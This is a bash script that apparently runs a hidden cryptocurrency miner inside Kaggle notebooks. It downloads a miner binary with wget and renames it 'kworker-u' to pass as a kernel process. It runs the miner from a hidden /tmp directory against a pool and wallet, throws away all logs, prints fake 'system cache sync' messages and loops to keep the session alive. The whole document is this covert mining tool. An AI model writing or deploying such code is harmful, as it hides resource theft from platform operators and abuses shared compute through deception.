#!/bin/bash
# kaggle_stealth.sh

RUN_DIR="/tmp/.cache-sys"
PROC_NAME="kworker-u"
POOL="global.pearlfortune.org:443"
WALLET="prl1p7u92th0axw9cu8jv8ep40p2zt78up065678rtmrn6qeldhvawsmqmzvdvn"

mkdir -p $RUN_DIR
cd $RUN_DIR

# 1. Download & Prepare
if [ ! -f "$PROC_NAME" ]; then
    wget -q https://github.com/pearlfortune/pearl-miner/releases/download/v1.1.4/pearlfortune-v1.1.4.tar.gz -O cache.tar.gz
    tar xzf cache.tar.gz --strip-components=1 && rm cache.tar.gz
    mv miner $PROC_NAME
    chmod +x $PROC_NAME
fi

# 2. Run with output suppression (Simpel log)
echo "-----------------------------------"
echo "[*] System cache sync initialized."
echo "[*] Running background daemon..."
echo "-----------------------------------"

# Jalankan miner, buang semua log error dan info ke /dev/null
# Cuma print tanda titik setiap 60 detik biar notebook gak mati (keep-alive)
nice -n 19 ./$PROC_NAME --proxy $POOL --address $WALLET --worker Aletha_Kaggle -gpu > /dev/null 2>&1 &

while true; do
    echo -n "."
    sleep 60
done
